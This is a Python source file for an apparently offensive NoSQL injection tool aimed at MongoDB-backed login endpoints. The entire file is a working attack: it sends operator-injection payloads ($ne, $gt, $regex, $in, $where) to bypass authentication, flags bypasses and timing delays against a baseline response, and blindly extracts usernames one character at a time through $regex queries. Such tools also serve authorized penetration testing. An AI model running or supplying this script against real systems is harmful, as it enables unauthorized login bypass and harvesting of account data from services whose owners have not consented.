#!/usr/bin/env python3
"""offensive-nosql - NoSQL injection (MongoDB) operator.

JSON-operator login bypass, regex-based extraction, $where timing, and the
classic array/param variant. Works on JSON APIs and form endpoints alike.
"""
import argparse
import json
import os
import sys
import time
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

OPERATORS = {
    "ne": {"$ne": None},
    "gt": {"$gt": ""},
    "regex": {"$regex": "^.*$"},
    "in": {"$in": ["admin", "root", "user"]},
    "where": {"$where": "1==1"},
}


def payloads(user_field, pass_field):
    out = []
    for name, op in OPERATORS.items():
        out.append((f"user-{name}", {user_field: {"$ne": None}, pass_field: op}))
        out.append((f"pass-{name}", {user_field: "admin", pass_field: op}))
    out.append(("array-user", {user_field: ["admin", "root"], pass_field: "x"}))
    out.append(("null-user", {user_field: None, pass_field: None}))
    return out


def run(a):
    log.banner("nosql")
    if not a.url:
        for name, body in payloads(a.user_field, a.pass_field):
            print(f"{name:<12} {json.dumps(body)}")
        return 0

    base = net.post(a.url, data=json.dumps({a.user_field: "x", a.pass_field: "x"}),
                    headers={"Content-Type": "application/json"}, timeout=a.timeout)
    log.info(f"baseline {base.status} {base.length}b")

    hits = []
    for name, body in payloads(a.user_field, a.pass_field):
        t0 = time.time()
        r = net.post(a.url, data=json.dumps(body),
                     headers={"Content-Type": "application/json"}, timeout=a.timeout + 5)
        dt = time.time() - t0
        success = (r.status in (200, 201) and r.length != base.length and
                   not any(s in r.text.lower() for s in ("invalid", "wrong", "denied",
                                                         "error", "unauthorized")))
        timing = dt > a.delay
        if success or timing:
            log.ok(f"{name:<12} status {r.status} len {r.length} {dt:.1f}s "
                   f"{'TIMING' if timing else 'BYPASS?'}")
            hits.append((name, r.status, r.length, round(dt, 2)))
            if success:
                log.raw("    " + r.text[:200].replace("\n", " "))

    if a.extract:
        log.info("ekstraksi regex (blind)")
        prefix = ""
        for _ in range(a.max_len):
            found = None
            for ch in "abcdefghijklmnopqrstuvwxyz0123456789@._-":
                body = {a.user_field: {"$regex": f"^{prefix}{ch}"},
                        a.pass_field: {"$ne": None}}
                r = net.post(a.url, data=json.dumps(body),
                             headers={"Content-Type": "application/json"},
                             timeout=a.timeout)
                if r.status in (200, 201) and r.length != base.length:
                    prefix += ch
                    found = ch
                    break
            if not found:
                break
            log.raw(f"\r    {prefix}", )
        log.ok(f"hasil: {prefix}")

    if not hits:
        log.warn("nol indikator NoSQLi")
    if a.evidence and hits:
        log.save(a.evidence, "nosql.txt",
                 "\n".join("\t".join(map(str, h)) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--user-field", default="username")
    p.add_argument("--pass-field", default="password")
    p.add_argument("--delay", type=float, default=4.0)
    p.add_argument("--extract", action="store_true")
    p.add_argument("--max-len", type=int, default=24)
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_nosql", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
